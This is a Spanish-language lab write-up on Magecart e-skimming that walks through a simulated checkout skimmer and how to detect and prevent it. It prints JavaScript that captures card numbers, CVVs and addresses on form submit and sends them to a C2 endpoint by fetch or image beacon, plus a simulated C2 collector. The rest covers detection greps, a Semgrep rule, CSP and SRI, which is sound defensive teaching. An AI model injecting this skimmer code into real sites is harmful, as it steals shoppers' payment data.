---
title: "Entender Magecart: cómo los ataques de e-skimming roban datos de pago"
slug: "understanding-magecart"
date: 2026-02-05
description: "Un análisis en profundidad del Laboratorio 1: cómo los ataques básicos de Magecart comprometen sitios de comercio electrónico para robar datos de tarjetas de crédito, y cómo detectarlos y prevenirlos."
categories: ["threat-intel"]
tags: ["magecart", "e-skimming", "javascript", "payment-security", "lab-writeup", "pci-dss"]
author: "PCI Oasis"
ShowToc: true
TocOpen: true
---

> **Solo con fines educativos.** Este artículo y el Laboratorio 1 tienen fines exclusivamente educativos. Los ejemplos de código muestran técnicas de ataque para ayudar a los profesionales de seguridad a entenderlas y defenderse de ellas. Nunca utilice estas técnicas en sistemas que no le pertenezcan.

## ¿Qué es Magecart?

**Magecart** no es un único grupo de hackers, sino un término general que agrupa a varias organizaciones cibercriminales especializadas en robar datos de tarjetas de pago de sitios web de comercio electrónico. Estos ataques también se conocen como:

- **E-skimming**: versión digital de los skimmers físicos de tarjetas
- **Web skimming**: robo de datos desde páginas web
- **Formjacking**: secuestro del envío de formularios
- **Skimming digital**: término genérico para el robo de tarjetas en línea

El nombre surgió de los primeros ataques dirigidos a carritos de compra basados en **Magento**, pero las técnicas han evolucionado para atacar cualquier sitio web que procese información de pago: Shopify, WooCommerce, plataformas de comercio electrónico a medida y más.

## Impacto real y brechas destacadas

Los ataques de Magecart han causado enormes daños financieros y de reputación en todo el mundo. El Laboratorio 1 simula técnicas similares a las de estas brechas reales:

| Incidente | Impacto |
|---|---|
| British Airways (2018) | 380 000 clientes afectados; multa de 20 M£ por el RGPD |
| Ticketmaster (2018) | 40 000 víctimas |
| Newegg (2018) | Ataque persistente durante un mes contra un gran minorista de electrónica |
| Macy's (2019) | Robo de datos de pago de clientes |
| Forbes Magazine (2019) | Página de suscripción comprometida |

Más de **70 000 sitios web** han sido comprometidos por grupos de Magecart desde 2015.

## Anatomía del ataque

Los ataques clásicos de Magecart siguen un patrón constante que el Laboratorio 1 muestra en un entorno controlado.

### Paso 1: compromiso inicial

Los atacantes obtienen acceso para inyectar JavaScript malicioso mediante:

- Credenciales de administrador comprometidas (contraseñas débiles, phishing)
- Explotación de vulnerabilidades del CMS (Magento, plugins de WooCommerce)
- Ataques a la cadena de suministro (compromiso de scripts de terceros)
- Ataques del lado del servidor (inyección SQL, RCE)

### Paso 2: inyección de código

El ataque consiste en **añadir código malicioso** al final de archivos JavaScript legítimos. En el Laboratorio 1 esto se muestra en `checkout-compromised.js`:

```javascript
// ============================================================
// LEGITIMATE CHECKOUT CODE (lines 1-239)
// ============================================================
;(function () {
  'use strict'
  // Normal checkout validation, UI updates, etc.
})()

// ============================================================
// MALICIOUS CODE INJECTED BY ATTACKERS (lines 240+)
// In real attacks: heavily obfuscated, minified, hidden
// ============================================================
;(function () {
  setTimeout(function () {
    // Skimmer initialization with delay to avoid detection
  }, 500)
})()
```

> **¿Por qué dos bloques IIFE?** El uso de expresiones de función invocadas inmediatamente (IIFE) separadas garantiza que el código malicioso se ejecute de forma independiente sin romper la funcionalidad legítima de la página de pago. Los clientes completan sus compras con normalidad mientras sus datos se roban de forma silenciosa.

### Paso 3: interceptación del formulario

El skimmer espera al envío del formulario de pago y captura todos los campos sensibles:

```javascript
form.addEventListener('submit', function (event) {
  const cardData = extractCardData()

  if (hasValidCardData(cardData)) {
    setTimeout(() => exfiltrateData(cardData), CONFIG.delay)
  }

  // CRITICAL: Allow legitimate checkout to continue
  // (No preventDefault() — victim doesn't notice anything wrong)
})
```

### Paso 4: extracción de datos

El skimmer consulta sistemáticamente los campos de pago usando varias estrategias de selectores:

```javascript
function extractCardData() {
  return {
    cardNumber: getFieldValue(['#card-number', '[name="cardNumber"]']),
    cvv:        getFieldValue(['#cvv', '[name="cvv"]']),
    expiry:     getFieldValue(['#expiry', '[name="expiry"]']),
    cardholderName:  getFieldValue(['#cardholder-name', '[name="cardholderName"]']),
    billingAddress:  getFieldValue(['#billing-address', '[name="billingAddress"]']),
    city:  getFieldValue(['#city', '[name="city"]']),
    zip:   getFieldValue(['#zip', '[name="zip"]']),
    email: getFieldValue(['#email', '[name="email"]']),
    metadata: {
      url:       window.location.href,
      timestamp: new Date().toISOString(),
      userAgent: navigator.userAgent
    }
  }
}
```

### Paso 5: exfiltración de datos

Los datos robados se envían a un servidor C2 controlado por el atacante, con fetch como vía principal y un beacon como alternativa:

```javascript
function exfiltrateData(data) {
  // Primary: AJAX POST
  fetch(CONFIG.exfilUrl, {
    method: 'POST',
    headers: { 'Content-Type': 'application/json' },
    body: JSON.stringify(data),
    mode: 'cors',
    credentials: 'omit'  // avoid sending cookies
  })
  .catch(() => {
    // Fallback: image beacon if fetch is blocked
    const img = new Image()
    img.src = CONFIG.exfilUrl + '?d=' + btoa(JSON.stringify(data))
  })
}
```

## El servidor C2 (comando y control)

El Laboratorio 1 incluye un servidor C2 de atacante simulado que muestra cómo se recopilan los datos robados. Los atacantes reales alojan su infraestructura C2 en:

- Servidores legítimos comprometidos (para no levantar sospechas)
- Proveedores de alojamiento "bulletproof" (resistentes a las solicitudes de retirada)
- Dominios que imitan servicios legítimos (p. ej., `google-analytics-cdn.com`)

El servidor C2 del Laboratorio 1 recibe y registra los datos de tarjeta robados:

```javascript
app.post('/collect', async (req, res) => {
  const stolenData = req.body

  // Validate if card data is "sellable"
  const validation = validateCardData(stolenData)

  // Log to file (attackers use encrypted databases)
  await logStolenData(stolenData)

  // Return success to avoid alerting the skimmer
  res.status(200).json({ status: 'ok' })
})
```

**Qué hacen los atacantes con los datos robados:**
- Venderlos en mercados de la dark web, a 5–30 USD por tarjeta
- Usarlos para compras fraudulentas de bienes de alto valor
- Combinarlos con otros datos para construir identidades completas
- Enviarlos a "mulas de dinero" para cobrarlos a través de intermediarios

## Recorrido técnico por el Laboratorio 1

### Estructura de archivos

```
01-basic-magecart/
├── vulnerable-site/              # Target e-commerce website
│   ├── index.html                # Store homepage
│   ├── checkout.html             # Checkout page
│   └── js/
│       ├── checkout.js           # Original legitimate code
│       └── checkout-compromised.js  # Legitimate + skimmer
├── malicious-code/
│   └── c2-server/
│       ├── server.js             # Data collection server
│       └── dashboard.html        # Stolen data viewer
└── test/                         # Playwright test suite
```

### Firmas de detección clave

El Laboratorio 1 le enseña a identificar estos indicadores críticos:

**1. Patrón de doble IIFE**

Dos IIFE separadas en el mismo archivo, sobre todo cuando un `setTimeout` envuelve el segundo bloque, son un fuerte indicio de código inyectado.

**2. Objetos CONFIG con URL externas**

```javascript
const CONFIG = {
  exfilUrl: '/lab1/c2/collect',  // external endpoint!
  delay: 100,
  debug: true
}
```

**3. Listeners de eventos de formulario que no llaman a `preventDefault()`**

Los manejadores de formularios legítimos suelen impedir el envío predeterminado. Los skimmers lo permiten de forma explícita para evitar ser detectados.

**4. Solicitudes de red a dominios que no son de pago**

Las solicitudes POST durante el proceso de pago a dominios distintos de su procesador de pagos son muy sospechosas.

## Métodos de detección

### DevTools del navegador

Abra DevTools (F12) y compruebe:

1. **Pestaña Network**: filtre por "collect" o "beacon" y busque solicitudes POST a dominios inesperados
2. **Pestaña Sources**: vaya a `checkout*.js` y busque `exfilUrl`, `CONFIG`, `extractCardData`
3. **Pestaña Console**: active "Preserve log" y busque mensajes de registro `[SKIMMER]`

### Análisis estático

```bash
# Exfiltration URLs
grep -r "exfilUrl\|c2Server\|collectUrl" --include="*.js" .

# Form event listeners
grep -r "addEventListener.*submit" --include="*.js" .

# Data extraction patterns
grep -r "cardNumber\|cvv.*expiry" --include="*.js" .

# Fetch/beacon patterns
grep -r "fetch.*POST\|new Image.*src" --include="*.js" .
```

### Regla de Semgrep

```yaml
rules:
  - id: credit-card-exfiltration
    patterns:
      - pattern: fetch($URL, { ... body: $DATA ... })
      - metavariable-regex:
          metavariable: $DATA
          regex: '.*(card|cvv|expir).*'
    message: "Potential credit card data exfiltration"
    severity: ERROR
```

## Estrategias de prevención

### Política de seguridad de contenido (CSP)

La CSP es una de las defensas más eficaces. Restrinja los orígenes de scripts y los destinos de conexión:

```http
Content-Security-Policy:
  script-src 'self' https://trusted-cdn.com;
  connect-src 'self' https://api.payment-provider.com;
  form-action 'self';
  frame-ancestors 'none';
  report-uri /csp-violation-report;
```

### Integridad de subrecursos (SRI)

Asegúrese de que los scripts cargados no hayan sido manipulados:

```html
<script src="checkout.js"
        integrity="sha384-oqVuAfXRKap7fdgcCY5uyk..."
        crossorigin="anonymous"></script>
```

### Defensas adicionales

- **Monitorización de integridad de archivos (FIM)**: detecte cambios no autorizados en archivos JavaScript
- **Auditorías de seguridad periódicas**: revise los scripts y las dependencias de terceros
- **Autenticación multifactor**: proteja las cuentas de administrador frente a compromisos
- **Monitorización de red**: genere alertas ante conexiones salientes inesperadas durante el proceso de pago
- **Iframes de pago**: aísle los formularios de pago del contexto JavaScript de su dominio

## Conclusiones clave

- Los ataques de Magecart inyectan JavaScript para robar datos de pago de forma silenciosa
- Los skimmers permiten que el proceso de pago legítimo continúe, lo que oculta el robo
- Los scripts de terceros son un vector de ataque importante
- Las políticas CSP pueden bloquear eficazmente las solicitudes de red no autorizadas
- La auditoría periódica de scripts y los hashes SRI aportan defensa en profundidad

## Pruébelo usted mismo

¿Quiere ver estas técnicas en acción? El [Laboratorio 1](https://labs.pcioasis.com/lab1) ofrece un entorno seguro y controlado para:

- Explorar el JavaScript comprometido y compararlo con el original legítimo
- Observar la exfiltración de datos en directo en las DevTools del navegador
- Ver el panel C2 del atacante con los datos capturados
- Practicar la detección con los métodos descritos
- Ejecutar pruebas automatizadas de Playwright para verificar el comportamiento del skimmer

**Siga aprendiendo:**
- [Laboratorio 2: skimming basado en DOM](https://labs.pcioasis.com/lab2): manipulación avanzada del DOM y monitorización de campos en tiempo real
- [Laboratorio 3: secuestro de extensiones del navegador](https://labs.pcioasis.com/lab3): abuso de API privilegiadas y ataques basados en extensiones
- [Matriz MITRE ATT&CK](https://labs.pcioasis.com/mitre-attack): asigne las técnicas de e-skimming al marco de referencia
- [Modelo de amenazas interactivo](https://labs.pcioasis.com/threat-model): visualice los vectores de ataque

---

*Participamos en [Google Summer of Code](https://github.com/pci-tamper-protect/e-skimming-labs/blob/stg/docs/GOOGLE_SUMMER_OF_CODE_IDEAS.md). Ayúdenos a crear nuevos laboratorios de ataque, herramientas de detección o motores de detección basados en ML.*
